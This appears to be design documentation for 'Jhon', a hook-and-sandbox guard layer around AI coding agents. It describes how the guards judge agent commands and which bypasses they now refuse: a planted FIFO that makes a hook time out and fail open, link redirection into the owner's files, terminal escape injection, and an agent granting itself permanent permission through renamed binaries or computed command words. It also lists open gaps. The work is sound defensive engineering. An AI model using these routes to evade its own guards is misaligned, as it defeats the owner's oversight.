# What safety-guard reads, and where it stops

safety-guard reads what a Bash line will run when it can read it: the
command itself, the strings a shell, an interpreter or a runner is given,
the text a program reads on its input or from a `<(…)` file, a script or a
git configuration file on disk, and a value a program runs as a command.
When it cannot read what will run (a fetched or generated script, a
descriptor it does not follow), it asks at the top level and refuses a
sub-agent. It is a filter, not a container: it reads the text of a line,
and some spellings still slip past it. What contains a command is the OS
sandbox (`sandbox.mode on`): the project, the temporary folders and the
caches are writable, everything else is read-only, whatever the guard let
through. In super-yolo, the owner's own mode, a line the guard cannot read
runs with a note, so there the sandbox is the only containment.

## A guard that does not answer (T301)

A guard that never answers does not let its call through. Under Claude
Code a PreToolUse hook that times out or fails lets the call go on to the
normal permission flow unless the hook sets `onFailure: "block"`, and a
command hook's default timeout is 600 s: a sandboxed command that planted
a FIFO where a guard reads a file of the project made every later call
from that folder wait 600 s and then run unjudged. Three layers refuse it
now:

- Jhon's own deadline, on every runtime and every Claude Code version.
  A run of a hook that gates a call (`jhon hook pre-tool`, each guard
  run alone, and Claude Code's `jhon hook agent-hooks` on PreToolUse) that
  has not answered in 9 s prints "jhon: <guard> (jhon hook pre-tool) did
  not answer in 9s (<the git still running for it, if any> was still
  running); the call is refused, as every call no guard judged is. Run the
  same call once more: a first read of a large repository can be slow, and
  the second is usually not. If it is refused the same way again, do not
  run it a third time: the owner runs `jhon doctor` (and `jhon deliver
  check <change>` for a PR), which name what is slow or blocked (a FIFO, a
  socket or a device where git or Jhon reads a file of the repository)." on
  stderr and exits 2, the refusal of both runtimes; pi's own refusal, past
  its 10 s, says the same. Nothing is kept between the two runs (T343): the
  call run once more is judged in full, as any call is. The process ends,
  a read blocked on a FIFO with it, and the processes it started (a git)
  are killed. The
  gating hooks answer in 67-103 ms (median) and 183-315 ms (p99) on a
  loaded machine; the longest legitimate wait inside one is route-guard's
  check of a PR's workspace members, 7 s, so 9 s leaves it room and stays
  under pi's 10 s. The hooks that gate nothing are not refused on time:
  SessionStart, PostToolUse (format-edit), Stop (context-notice,
  announce-stop), SubagentStop (return-shape), and git's merge gate, which
  git waits for with no timeout (a hang there stops the ref update; it
  never lets it through).
- Claude Code's own: the plugin's PreToolUse entry and each agent's
  guards entry carry `timeout: 15` and `onFailure: "block"`, so a guard
  hook that times out, cannot start, exits with a code other than 0 or 2,
  or prints JSON Claude Code cannot read blocks its call. A missing jhon
  binary therefore blocks every tool call, as it already did in pi, and
  there is no jhon to run `jhon sync` with: install it again from a
  terminal of your own (`curl -fsSL
  https://raw.githubusercontent.com/jachavarro2004/jhon-agent/main/install.sh
  | sh`, install.sh), or build it in Jhon's source checkout (`go build -o
  build/jhon ./engine/cmd/jhon`) and run `build/jhon sync` there. Claude Code older than 2.1.295 ignores the field
  (2.1.273 loads the hooks and drops it), so there Jhon's deadline is the
  only layer; `jhon doctor` warns of it, with the fix (`jhon setup`). In a
  Code Mode session a PreToolUse hook that times out is refused with or
  without the field. `onFailure` does nothing on Stop and SubagentStop, and
  a failed SessionStart or PostToolUse hook has no call to hold, so those
  entries keep Claude Code's defaults.
- pi's own: a guard that does not answer in 10 s, that cannot start, or
  that exits with a code other than 0 or 2 refuses its call
  (shell/lib/guards/guards.ts), as before.

### The files Jhon reads of a project (T301)

The sandbox lets a command write the project, its `.git` included, so a
file the hooks or `jhon sandbox run` read there, outside the sandbox, can
be one that command left: a FIFO, a folder, a link to a device, a file
too large, a link to a file outside the project. Jhon opens each without
waiting (a FIFO opens at once and is never read), judges what it opened
(only a regular file is read) and reads at most a limit. A file that fails
is read as one that cannot be read, which is never read more permissively
than its content would be:

- the `.git` file, a worktree's `gitdir` file and a `commondir` file (64
  KiB; a link is followed, as git follows it): one that cannot be read
  proves no repository folder, as a `.git` file nothing points back at;
- the LDD config (1 MiB; this repository's is 557 bytes; a link is not
  followed): absent, the defaults, what an agent could make it by editing
  the file;
- a change's tasks file (4 MiB; the largest task record of this
  repository is 355 KB; a link is not followed): no record;
- a PR's body file (`gh --body-file`, 256 KiB, GitHub's 65,536
  characters): it names no pull request, so the PR still waits for its
  members';
- a script the line runs (512 KiB, as before): judged by the line's words,
  as an unreadable script was; a link is followed, as the shell follows it,
  and its content judged;
- an untracked file the route counts (1 MiB): no line counted, as for one
  over the limit;
- every other file of a change, record, report, project manifest or
  configuration the hooks read, and the file format-edit reads before and
  after the project's formatter (64 MiB, links followed); the install
  record and its old copy in the cache; and the transcripts scope-guard,
  the stale-session note and the context notice read (a regular file of
  any size; scope-guard reads its writer's only for a call the scope
  decides, T276).

These are the reads of the gating hooks (pre-tool and each guard, among
them scope-guard's transcript, the install record a `jhon sync` line's own
HOME names and the folder listings an unread command word is matched
against, and agent-hooks), of context-notice,
format-edit and the stale-session note, and of `jhon sandbox run`, `status`,
`risk`, `deliver check`, `settings` and `executions`. A file Jhon does not
read is said with its limit and, for a link, the fix: "<file> is a symbolic
link, which Jhon does not read: only a regular file of at most 1 MiB; fix:
put the file itself at <file> in place of the link (it points to <target>)";
`jhon settings`, `risk`, `status` and `deliver check` say it alike, and
`deliver check` adds it to a missing record's note for a tasks file.

git itself waits on a FIFO where it reads the repository's HEAD, config,
index, refs, an included config file, its excludes or attributes file, or a
.gitignore of a folder it walks. Every git Jhon starts to read (the hooks',
doctor's, `status`, `risk`, `deliver check`, `executions`) runs in a process
group of its own and is killed with that group past its deadline: 5 s for
a quick read (`git rev-parse`, `git config`, …), 10 s for any other, under
the 15 s the pi status bar waits for `jhon status`; a jhon that ends
first ends its git reads with it (on Linux the kernel kills a git whose jhon
died, a status bar's kill included), so no blocked git is left behind. A
read stopped so counts as git failing ("no repository"),
and a later git read in the same folder fails at once. A hook that gates a
call refuses it ("jhon: <guard> (jhon hook pre-tool) could not read the
repository: git <args> (in <folder>) did not answer in 5s and was stopped;
the call is refused …", with the same advice as the watchdog's); a command
says "jhon: git <args> (in <folder>) did not answer in 10s and was stopped,
so what it reads counted as unread: … run `jhon doctor` …". Jhon's write
of git for a change (a config entry, a move) and `jhon sync`'s and `jhon
publish`'s git on the owner's source checkout keep no deadline.

`jhon doctor` never waits on a planted file: its project section first
names each FIFO, socket or device where git or Jhon reads a file of the
repository (the `.git` entry, every file of the git folder and the common
dir but their objects, logs and hooks, objects/info, the files the
repository's config includes through `include.path` and `includeIf` (at
most 16 files, 4 deep, read without running git) and the files its
core.excludesFile and core.attributesFile name, the LDD config, and the
work tree's top-level .gitignore, .gitattributes, .gitmodules and
.mailmap), with the command that removes it; where git needs the file it
also puts a working one back: for HEAD `rm <HEAD> && printf 'ref:
refs/heads/%s\n' <branch> > <HEAD>` (the branch the refs hold: main, master,
else the first), for config `rm <config> && git -C <top> init -q` (a
default config; the remotes are added back with `git remote add`), for the
index `rm <index> && git -C <top> reset -q` (rebuilt from HEAD; what was
staged is unstaged). A file it does not look at (a .gitignore below the
top) stops one of its own git reads at the deadline instead: it names that
git and the command that finds the file, `find <top> \( -type p -o -type
s -o -type b -o -type c \) -print`. A change's file with a million added
lines no longer takes the route minutes to read.

### What Jhon writes where a sandboxed command can write (T301, L149 A1)

A sandboxed command can write the cache, the scratch roots and the
project, so a link it plants there could make Jhon, outside the sandbox,
replace or create a file of the owner's (the context notice's band file in
`~/.cache/jhon/context-notice/<session>`, linked to `~/.bashrc`, replaced
it). The context notice's band file and the full-context mark of a session
now live in Jhon's state folder (`$XDG_STATE_HOME/jhon`, read-only to a
sandboxed command), and each write there or under a folder a sandboxed
command can write opens the file without following a link and without
waiting (O_NOFOLLOW, O_NONBLOCK) and changes it only when it is a regular
file of the owner's (truncated after that check), or creates it new
(O_EXCL): the record of `jhon executions` and the delivery record (their
temporary files in the project), the copy of the git index (`/tmp`),
executions' locks (`~/.cache/jhon/locks`), the first run's cut marker,
the copy of a testmon record's write-ahead log and the pytest plugin's
folder (`~/.cache/jhon/testmon`, `~/.cache/jhon/pytest`: made new, and a
folder found there is used only when it holds the plugin's own module
and entry point), the LDD config's review
migration. A folder of the project replaced by a link still leads a new
record there (a file of Jhon's own name; no existing file is changed).

The testmon records stay writable to a sandboxed command: pytest-testmon
writes its record there from inside the sandbox. Jhon reads them outside
it (T312): the counts, the record's state, the tests a change reaches, the
run's private copy and the first run's cut marker. Each of those opens the
file without following a link and without waiting, and reads it only when
it is a regular file of the owner's within its limit (1 GiB for a record
and its write-ahead log, 4 KiB for the marker), reached through no link
at a folder below the cache, with its `-wal`, `-shm` and `-journal`
regular files or absent. Anything else planted there (a link to another file or to
`/dev/zero`, a FIFO, a folder, a larger file, a link at the records'
folder) is no record: the reader says what it says when there is none.
python3's sqlite3 opens the record by its real path after that check.

What a record holds is the sandbox's to write too (T324). A run that ends
over a partial record opens each not-run test's module to see whether the
test still exists. The module is reached from the project's top level one
folder at a time, none followed if it is a link (a folder swapped for a
link meanwhile is refused at the link), and read only as a regular file,
without waiting, within 1 MiB; a name that is absolute or holds an empty,
`.` or `..` part opens nothing. So nothing outside the project is opened,
and a link inside the project is not followed either: a test module, or a
folder of tests, the project reaches through a link of its own is not read.
Such a test is not kept (pytest-testmon runs a test it holds no record of,
as new), and the run's note names the first such module, clipped. The
python3 that reads or merges a record is the first on PATH outside every
folder the sandbox of the folder Jhon started in, or of any project whose
record it reads (`--root`, a member's `--repo`), may write, found as
bubblewrap is; with none, a record reads as one python3 cannot read. Its output is capped at 16 MiB (more is
no record, never a part of it), its whole process group is killed at the
2-minute cap, and no file it writes grows past 1 GiB. Its temporary
files are sqlite's, in Jhon's temporary folder, which sqlite removes from
the folder as it opens them: nothing is left there after it, killed or not.

### What stays open (T301)

- A process a git of Jhon's starts that leaves its process group (a
  double fork) is not ended with it, nor by the watchdog, which ends the
  hook's children and theirs as /proc lists them. Nothing Jhon runs does
  that today.
- A script the line runs that is a FIFO (or a folder, a device, one past
  its limit) is judged by the line's words, as an unreadable script always
  was: what a FIFO gives the shell is written at run time, like a script
  the line writes itself. The sandbox contains what it runs.
- Not yet written without following a link: the file
  `JHON_EXECUTIONS_REPORT` names (the caller's) and `jhon audit --draft
  <folder>` in a folder of the owner's choosing (the default is the state
  folder). The testmon records' own copies keep their rules (regular files
  only, no link followed: T299).
- python3's sqlite3 opens a testmon record by name after Jhon judged it
  (T312): a sandboxed command that puts a FIFO or a link there between
  that judgement and sqlite's open makes that read wait at most 2 minutes
  (then the record counts as unreadable) or read another record. Jhon's
  writes in the records' folder (the run's locks and copies, publishing a
  record, the sweep) still follow a link put in place of the folder itself.
- git, which Jhon runs outside the sandbox by its bare name, is still the
  first on PATH: only python3 is found outside the folders a sandboxed
  command may write (T324).
- `jhon sync` and `jhon publish` run git on the owner's source checkout
  with no deadline: a FIFO planted in that checkout's `.git` holds them
  until the owner stops them.

## What a project's names do on the terminal (T317)

A value a project or a sandboxed command chooses (a change's folder, the
project's folder or a project's, a branch, a file, a worktree's folder, a
workspace member's name, the test command, a transcript's fields, the
first run's cut marker) reaches the owner's terminal, and through a hook's
refusal the model, inside a message's words. Printed raw, a carriage
return or an escape sequence in it drew a line of its own over the message
(`archive refused: …`, a guard's refusal), set the window's title or
hid the text after it, a bidi override reordered it, and a newline started
a line Jhon never wrote.

The CLI's words and the hooks' refusals now reach stdout and stderr
through one writer (`typed.Words`) that escapes each control and format
character as Go writes it (`\x1b`, `\r`, `\u009b`, `\u202e`, `\xff` for an
invalid byte) and keeps the message's own line ends and tabs, and each
such value inside one line of a message is shown with its line ends
escaped too (`typed.Shown`): `jhon status`, `init`, `executions run` (its
dry run, its lines and its notes), `executions verify`, `deliver check`,
`grant`, `mode`, `workspace`, `doctor` and its project lines, `audit`'s
session line, `publish`, `settings` and `sandbox status`, a usage error's
argument, a review step's subject, the Engram queue's notes, cleanup's
worktree and branch, the approval list of `jhon start`, `jhon hook
merge-gate --install`, `jhon grant --always`'s lines and refusals and
`--list`'s always lines, the ask's always line (a typable folder or project
quoted as T308 quotes a line; one holding a control or format character
named in words, with no line), and every guard's refusal (safety, vcs, secrets,
scope, inspect and framework-guard escape the whole one-line reason;
route-guard, whose reasons are numbered steps over several lines, the
branch, change folder, archive folder, variable or key, surfaces and
command it names), an ask's reason and a guard's note. Every other
character is printed as it is: an ordinary name, a letter of any script
and an emoji read as before, byte for byte. A zero-width non-joiner or
joiner (U+200C, U+200D) between two letters, marks or emoji is a
Persian, Hindi or emoji name's own and stays; alone, at a value's edge,
beside a space, punctuation or another format character, or repeated, it
is escaped. A value that cannot be typed safely, a joiner included, still
gets no line to type, only words (T308).

Not through that writer, as before: a `--json` document and a hook's JSON
answer (the encoder escapes every C0 control itself; a C1 or a format
character stays in the string as UTF-8, for the reader that decodes it;
an ask's reason and a note are Jhon's words and are escaped inside it),
a bare value a script reads with `$(…)` (`jhon settings get <key>`,
`jhon version`, `jhon contract`'s `shell <version>`, `jhon sandbox
profile`'s one word, `jhon review freeze`'s `BASE=` lines, `jhon hook
pre-tool --matchers`), which carries the value as stored, a tab, a
backslash and a joiner included, the output of a command the owner asked
Jhon to run (a test command's own output is the owner's program's:
streamed, or held and printed whole in a parallel run, as it wrote it;
bubblewrap's own `bwrap: execvp <path>` is its output too), what a
terminal program draws on purpose (help's colours, setup's screen), and
the files Jhon writes. The dry run shows what it would run as `sh -c
'<command>'` quoted so that the line, typed in the project's folder in
fish, bash, zsh or sh, runs exactly that command (a quote or a backslash
in it is the command's own).

Still open: an error a command returns (`jhon: <error>`) has its controls
escaped by the writer, but a newline a value put in it still starts a new
line; so does a line of words this section does not list. The session
brief hands `executions_always`'s entries to the model as a YAML value,
where no line break reaches it.

## What a guarded call costs (T276)

The budget is a p95 under 1 s per hook. Measured with a script that runs
each hook 30 times per case (`jhon hook pre-tool` as the orchestrator's
render names it and as pi calls it, each guard alone, and `jhon hook
agent-hooks` on PreToolUse; Bash, Edit, Write and Read), in a small
repository, in one with 5 worktrees and a workspace of 3 members, and with
a 20 MB transcript, and once more traced (every program started, every
file and byte read; odd/tasks/phase2-guards.md L197, L198): every hook was
already under budget (the highest p95 165 ms, on a loaded machine), and three
costs were paid on calls that did not need them. They are gone, and no
verdict changed (tools/guarddiff: 0 of 6,385 lines; 2,817 removals aimed at a
linked worktree, test/guards/testdata/worktree_removal_decisions.golden.gz, judged as
main judged them) but in one state, the stalled list below:

- **The worktrees are listed when a judgement needs them.** safety-guard
  ran `git worktree list` (and, before it, the `git config --get-regexp`
  that names the filter drivers jhon's git turns off) for every Bash line.
  It lists them now the first time a write or a removal lands outside the
  working set's roots and the scratch roots: a linked worktree outside
  `<project>-worktrees` is the project's own to remove, as before. Two git
  processes fewer per Bash line (11 to 9 for pre-tool in a small
  repository). The one verdict that differs from before: with a FIFO
  planted where `git worktree list` reads (a worktree's `locked` file), a
  line whose verdict needs the list is refused as one whose repository
  could not be read, as every Bash line was before, and a line that never
  needed it gets its verdict as without the FIFO (168 of 939 calls of the
  table needed the list).
- **scope-guard reads its writer's transcript only when the scope
  decides.** A bounded writer's scope comes from its own transcript, read
  whole (20 MB in a long run, about 16 ms) on each of its Bash, Edit and
  Write calls. A shell line that writes nothing, which no scope refuses
  or notes, and any other tool, are judged without reading it; an Edit, a
  Write and a line that writes read it as before, the coordinator's
  corrected surfaces included.
- **pi starts one hook process per call.** An edit or a write started
  `jhon hook pre-tool` before it and `jhon hook format-edit` after it.
  pi's payload now asks (`jhon_formatter_query`) and pre-tool answers
  `jhonFormatter: "none"` when no formatter could ever take the file: its
  extension is none of the ones Jhon's formatters take (`.go`, `.rs`,
  `.py`, `.js`, `.jsx`, `.mjs`, `.cjs`, `.ts`, `.tsx`, `.mts`, `.cts`;
  discover.MayFormat, read from the same table as discover.FormatterFor);
  pi then runs no format-edit for that call. Not whether the project states
  a formatter at the call: pi judges every sibling call of a message before
  any of them runs, so a `go.mod` or a prettier another call of the same
  message writes gives the file one by the time its result comes. A `.go`
  file in a folder with no `go.mod` therefore still runs format-edit (2
  processes), and a `.md`, `.txt`, `.json` or `.yaml` file does not (1).
  A call pre-tool said nothing of runs format-edit as before. Claude Code's
  calls, and any payload without the question, get the answer as before.

Paid on every call and kept, because each is the check itself: the
project's root and the workspace members' roots (`git rev-parse`, 5 to 19
per Bash, Edit or Write call in the measured repositories), the merge gate route-guard reinstalls before each Bash line of
a project under LDD (`git config --local --get-regexp ^hook.jhon-merge-gate`
and the default branch: the gate holds because a line that removed it is
followed by a call that puts it back), and Claude Code's sandbox probe
(bubblewrap) for a Bash line it wraps. No hook reads the session's main
transcript on a guarded call; the Stop hooks (context-notice,
announce-stop) read it once per turn.

## What the audit counts of the guards (T275)

`jhon audit <session>` states what the guards did to the session's calls as
its `friction` (`--json`: `friction`; the human output: `friction` lines).
It reads the session's files line by line, its sub-agents' too, so a
session the checks cannot read (an audit-error) is counted by `--all` as
well:

- **Tool results**, each call once by its id; a call a session gives
  twice is counted once, its copy under `--all`'s `left_out.repeated`.
- **Stops**, the phase gate's (tools/phasegate, T270, counting rule 2): a
  guard's refusal (its name and a colon in a result's first 90 characters,
  600 after Claude Code's older `PreToolUse:<tool> hook error: [...]`
  prefix), classed by the phase gate's own wording classes (a test holds
  the two lists equal); a sandbox stop (its note's reason, or a program's
  `Read-only file system`); a hook timeout, the guard `hook-timeout`.
  `per_guard` and `per_class` use the phase gate's names, so they compare
  with its baseline. A timeout counts under `hook timeout`, and the refusal
  of a run whose git read stalled (T301, after the baseline) under `hook git
  stall`; the watchdog's refusal that names the git still running, and one
  past the first 90 characters of a Claude Code hook-error result, are
  counted too (the phase gate's pattern misses them: see the baseline
  below).
- **Hook timeouts by what they name** (`timeout` rows): the watchdog's
  `jhon: <what judged> (jhon hook <hook>) did not answer in 9s[ (<git> was
  still running)]` (`watchdog`), a stalled git read's `jhon: <what judged>
  (jhon hook <hook>) could not read the repository: … and was stopped`
  (`git stall`), each by what judged (a guard, or `the sandbox wrap`, which
  pre-tool names on every Bash call with the sandbox on) or the hook, and
  pi's own `jhon hook <hook> did not answer in 10s` (`runtime`). The audit
  reads the first two with the words the hook builds them with
  (hook.ExpiryRefusal, hook.StallRefusal, hook.RefusedTail): a test builds
  each through those functions, so a reworded refusal fails a test instead
  of going uncounted. Claude Code's own 15 s timeout is not counted: no
  transcript the repository holds shows what it leaves.
- **Asks** by class (`ask` rows): Claude Code's PreToolUse answer that asks
  (the hook's output its `hook_success` attachment keeps), pi's
  `jhon-owner-authorization` entry (the owner's yes) and a call blocked with
  `…: the owner did not authorize it`. A question naming two classes counts
  once in each. A sub-agent's ask that became a refusal is a stop (`owner's
  grant`).
- **Notes** by guard and class (`note` rows), never a stop, read only
  where the guards give them, and there only at the start or after another
  note's `; ` (pre-tool joins the guards' notes so): in Claude Code, a
  PreToolUse hook attachment's `additionalContext` (given as
  `hook_success`'s stdout or as `hook_additional_context`: the same note
  both ways counts once), never a tool result; in pi, a part of the result
  after the tool's output that opens with a note, up to its first blank
  line (the shell appends the guards' notes as a part of their own, the
  formatter's note after a blank line, the LDD reminder and the budget
  notices as later parts), never the output part. `delivery`
  (route-guard), `advisory` (safety-guard), `sandbox opening`
  (safety-guard), `LDD not set up` (route-guard), `scope writes`
  (scope-guard), `allowed by mode` (the guard is not in the note's text:
  `mode`; the modes' log names it), `other`. A note a result only quotes (a
  grep, a file read back, a reminder or a formatter's line, a later part
  that does not open with it) is not one, and names no pass.
- **Calls a mode or a grant let through** by class (`allowed` rows): each
  class a mode's note names (`allowed by the owner's yolo mode: push: …`),
  and the outside-write a sandbox opening names `by the owner's
  outside-write grant` (`grant`) or `by the owner's yes for this session`
  (`session yes`). `jhon audit --all` adds `mode_allowed_by_class` from the
  modes' log (`allowed.jsonl`). A grant that covers a safety-guard ask
  passes with no note and no log line, so it is not counted yet.
- **Writer routing**: pi's writer mode routing an edit to a builder, no stop.
- **A builder for an outline slice**: route-guard's refusal of a
  `jhon-builder` launch while the change's current slice has no tasks
  (`a jhon-builder is not launched for <change> while Slice <n> is only an
  outline: write Slice <n>'s tasks in tasks.md first (jhon status: next
  tasks)`, docs/ldd.md). A stop, and no wording class of the phase gate's
  names it: it counts under `other`.
- **Merges refused for no RED before GREEN** (T328; `merges_refused_no_red`;
  the human line `merges refused for no RED before GREEN <n>`, printed
  always, 0 included): each result of a merge check, `jhon deliver check
  <change> --action merge`, that says `merge  not ready` (or, with
  `--json`, `"action": "merge"` and `"ready": false`) and gives as a reason
  that the change's or a member's RED before GREEN is not on record. No
  stop: the route-guard's refusal of the merge itself never says why the
  check was not ready, and its class (`slice or delivery discipline`)
  holds every delivery step, so the check's own words are what tell this
  cause apart. A check run again counts again; a call given twice counts
  once.

A stop is never counted as what worked: `worked` said "<guard> stopped N
call(s) and the agent went on" when the next call went through, a success
made of a call the guard cost the agent (L1764). The stop is friction; what
it cost stays in `--all`'s guards table (lost time, stuck).

`jhon audit --all` sums the friction of every session it reads since the
cutoff as the phase gate counts it: each call once across sessions, pi's
read first, so the Claude Agent SDK's copy of a pi call is `bridge_copy` and
a resumed session's copy `repeated`; a project folder whose name holds
`jhon`, a scratch folder (`/tmp`, `/var/tmp`, …) and the SDK's transcripts of
a pi session (first entrypoint `sdk-ts`) are left out, each counted apart
(`left_out`); `per_runtime` splits the rest. Each row carries its count per
100 tool results.

The phase gate's counter (tools/phasegate, T270) is not this one, and
`--all` says how (`baseline`, in the JSON and the human output):
`stops_as_t270` and its rate per 100 are the same counted results judged
by the phase gate's own classify, and `files_of_counted_sessions` the
transcript files (main and sub-agents') of the sessions this count counted;
the known differences are listed: its timeout pattern reads only the first
90 characters and misses the watchdog's refusal that names git and the git
stall; it keeps files by their own change time and a result with no
timestamp at its file's time, where this count keeps the sessions whose
main file changed since the cutoff and drops such a result; it counts files
as sessions and judges each file alone (a file with no tool result is one
of its sessions, a file whose results are all copies is not), where this
count judges a session whole, so the two file counts differ (43 here, 47
there on the repository's fixtures); it reads every `.jsonl` under the transcript
folders; it counts a delivery note at a line's start in any result; asks,
notes and passes have no counterpart there. Compare `stops_as_t270` with
the baseline's stops, and this count's stops with the next record of the
same counter.

A stop is read from a result's text, never from its error flag, as the
phase gate reads it. In the repository's fixtures every stop is an error
result (17 of 17 in 147 results); the flag would be safe for a guard's
refusal and a timeout (Claude Code's hook error and pi's blocked call are
errors), not for a sandbox stop, whose command may exit 0 after the
refused write (`|| true`, a later command of the line).

A gating run whose git read stalled is recorded as `deny`, exit 2, with the
refusal as its reason and `jhon.hook.stalled: true` (T275, L193 A2). The
record is handed off before disarm and before the answer is written, so an
allow recorded while the watch is still armed is [provisional](telemetry.md)
(T335). A watchdog that fires first can record its own deny instead. If the
deadline arrives during handoff, the watchdog waits up to 200 ms for the
record and disarm. If it then refuses the run, it does not add a second
record; a provisional allow may be visible. Telemetry
opens the day's file without blocking and
writes only a regular file of the user's (boundedfile.Append); a FIFO, a
link, a device or a folder there is no record. A FIFO at that file made
every guarded call wait for the watchdog (9 s, then refused) on 0.5.0-rc.2.

## The working set is the project (T281)

What the guards call "the project" is the session's working set: the
repository the session runs in, its worktrees (`<root>-worktrees`), the
workspace members its primary lists and that joined (with theirs), and each
`sandbox.allow_write` folder the sandbox opens for writing (absolute, not the
home, reached through no link). The sandbox already writes there; the guards
now agree with it:

- An Edit or Write there is no outside-write ask; a removal there is judged
  as one in the project.
- What stays refused there is refused as in the project: removing the top
  of a member, an `allow_write` folder itself or a repository inside one; a
  credentials file; a `.git` config or hook; Claude Code's settings ask or
  are refused as anywhere.
- A path is judged by its real path: a link into the set is inside, a link
  out of it is outside.
- route-guard judges a `gh` line given `--repo`/`-R` in the repository it
  runs in (a `cd` or `-C` there) when that repository is in the set and one
  of its remotes is the repository named; otherwise at the session's root,
  as before. A bounded writer's surfaces may name paths in any repository of
  the set.
- A member the primary lists, joined, with no mode of its own takes the
  primary's mode in a session of that workspace (the owner's decision); the
  note says `super-yolo mode, from <primary>`, and `jhon mode` there says it
  too. A member with its own mode keeps it; a repository only
  `allow_write` names, an unlisted sibling and a member that has not joined
  take no other mode.

Outside the set nothing changed: a repository declared nowhere asks (an
Edit) or is refused (a removal) as before. A sibling that ran `jhon
workspace join` while the primary's config does not list it is no member:
the outside-write ask, a removal's finding, the sandbox's note, `jhon
workspace list` and `jhon doctor` say so, with the `workspace:` entry that
lists it.

## Whose grant and mode answer an ask after a `cd` (T344)

An ask is answered by the grants and the mode of the repository it acts
on, and after a `cd` (or `git -C`, `GIT_DIR`) to a folder the guard cannot
read, that repository is unknown: no grant or mode covers it, and the
refusal says to run the act in the project's own folder, written
literally, instead of naming a grant. A container engine named by context
or host (`docker --context`, `-H`, `DOCKER_CONTEXT`, `DOCKER_HOST`, podman
and compose alike) is no repository: its `deploy` ask after such a `cd` is
the session's project's, as the same line with no `cd`; in another
project's folder the guard can read it stays that project's, as every ask
there does (L157, L183).

## Always: the class in this project, until revoked (T274a)

The owner's answers to an ask are once, this session, always and no
(odd/tasks/phase2-guards.md L222). "Always" authorizes the class in this
project, until he revokes it: the repository's main checkout, every linked
worktree, and, for a member its primary lists and that joined, the whole
workspace (a member's always is recorded under its primary, so an always
granted from a member covers the whole workspace). Another repository, a
sibling the primary does not list, or one that has not joined is another
project. The project is named by its main worktree's path: a repository
re-created at the same path inherits its always grants.

- `jhon grant <class>… --always [--root <path>]` creates it; `jhon grant
  --revoke <class>… --always` revokes it; `jhon grant --list` lists it as
  `always (until revoked)`, and `--list --json` under `"always"`, apart from
  the grants for a while (`"grants"`). It is read wherever a grant for a
  while is: an ask of its class in the project passes, for a sub-agent too.
- A write outside the project stays per folder (S6): `jhon grant
  outside-write --always --folder <path>…` covers the project's writes
  below each folder, by real path (a link out of it lends nothing).
  outside-write always without `--folder` is a usage error, and so is
  `--folder` with any other class. A folder that is no git repository
  takes no always: there the owner answers once or for this session.
- **Never always for a folder the hard line covers** (S10), by containment
  in both directions, after resolving links: a folder that IS, is INSIDE
  or HOLDS a protected place is refused. The places: `/`; the system's
  folders (`/etc`, `/usr`, `/bin`, `/sbin`, `/lib*`, `/boot`, `/dev`,
  `/proc`, `/sys`, `/run`, `/var` but for `/var/tmp`); the user's runtime
  directory (`$XDG_RUNTIME_DIR` and `/run/user/<uid>`, where the session's
  sockets live); the home itself (a folder inside it is admitted, one that
  holds it is not); another user's home (under `/home`, `/Users`,
  `/root`); jhon's state; the project's own folders (its main worktree and
  `<root>-worktrees`, whose writes need no always); and whatever the
  sandbox's own fence keeps closed (the judgement of `sandbox.allow_write`
  and of the guards' openings: the credentials and framework folders,
  jhon's settings, a path with a hidden part, an XDG configuration, data or
  state home, in either direction). `/opt`, `/srv`, `/mnt` and `/var/tmp`
  are admitted: an always there is the owner's explicit act. The store
  refuses such a folder, `jhon grant` exits 2 with ``<folder> takes no
  outside-write always: <why>; answer its ask once or for this session
  instead``, the ask never offers a line the command would refuse, and the
  store's one reader drops a record of such a folder (hand-made, or one a
  later setting made protected): it grants nothing and `--list` does not
  show it. Independently of the folder, a write whose resolved target is
  inside a place above (a link out of the granted folder into `/run`, say)
  is never covered. A hidden folder below a granted one is not such a
  place: the owner's always names the folder and what is in it, so
  `<granted>/.config/fish/config.fish` is covered; the user's own
  configuration, the fence's, is never below a granted folder, since a
  folder holding it is refused.
- **Never always: destroy, publish and deploy**, by any path (the command,
  a dialog that runs it, a hand-made record): `jhon grant destroy --always`
  exits 2 with ``destroy is never granted always (the owner's rule: destroy,
  publish and deploy are asked each time): answer its ask once, or grant
  it for a while with `jhon grant destroy --for 30m` ``, and writes nothing;
  a record of one in the store grants nothing.
- **The store** is jhon's state: one file per project, class and folder
  under `$XDG_STATE_HOME/jhon/always/`, beside the grants (no released
  jhon reads it: an older one would read a folder inside `grants/` as one
  more project's and list its records live until 9999), named by the hash
  of the three (a copy under another name grants nothing), written to a
  new temporary file opened without following a link and renamed into
  place, in a folder that is refused when it is a link, and read without
  following a link. Every always grant and revocation goes to its own
  history there (`always/history.jsonl`) with the expiry
  `9999-12-31T23:59:59.999Z` and its scope; the audit reads both
  histories, so revoking a grant for a while ends no always grant of the
  class, nor the reverse, and the grants' own history holds no always line
  an older jhon would over-read. Like the grants, the whole state folder is
  read-only inside the sandbox and refused to every agent's write: Edit and
  Write, a redirect, `cp`, `tee`, `ln`, `mv`, `touch`, an extraction into
  it (`tar -x` with `-C`/`--directory`, or in it as the cwd) and a FIFO made
  there (`mkfifo`, `mknod`), the last two since T274a's verify round.
- **No agent grants itself always** (S10): `jhon grant` by its name is the
  owner's act unless it only lists; under any other name (a copy, `go run
  …/cmd/jhon`, through `sh -c`, `env`, `xargs`) the guard reads the line
  by `jhon grant`'s own option table (`grant.GrantOptions`, which the
  command parses by, so the two cannot drift): every option is skipped with
  its value, in any order, as often as given, and a line with an option
  only a grant or a revocation takes (`--always`, `--folder`, `--for`,
  `--session`, `--revoke`) is the owner's act with no class after it
  (`xargs` gives it). `jhon mode` is read by its own table the same way,
  and both commands reach an option only through the table and a handler
  map keyed by it (test/architecture holds their sources to no literal
  option).
- **jhon under another name.** Every program keeps main's reading of the
  owner's acts. Beyond it, the guard reads a line as jhon's only when its
  program may be jhon under another name: one run by a path (`./x`,
  `/tmp/j`, `~/bin/j`, `$HOME/j`) or by a name the shell computes, `go run`
  of jhon's package, or a bare name the same line defines (a function, an
  alias) or finds after changing PATH (`PATH=…`, `export PATH`, `env
  PATH=…`, `hash -p`); wrappers (`command`, `nohup`, `time`, `nice`,
  `env`, `xargs`, a shell's `-c`, a here-document) are looked through. For
  such a program it reads the words as the shell builds them (braces
  expanded), refuses `grant` or `mode` followed by a word the shell
  computes, and a computed first word (`$(echo grant)`, `gran[t]`, an
  array) followed by jhon's options, classes or modes; in an editor's or
  an interpreter's own line (`nvim -c '!…'`, `python -c`, `awk
  'BEGIN{system(…)}'`) it refuses a program run by a path or a computed
  name followed by `grant` or `mode` and, before that command ends, a
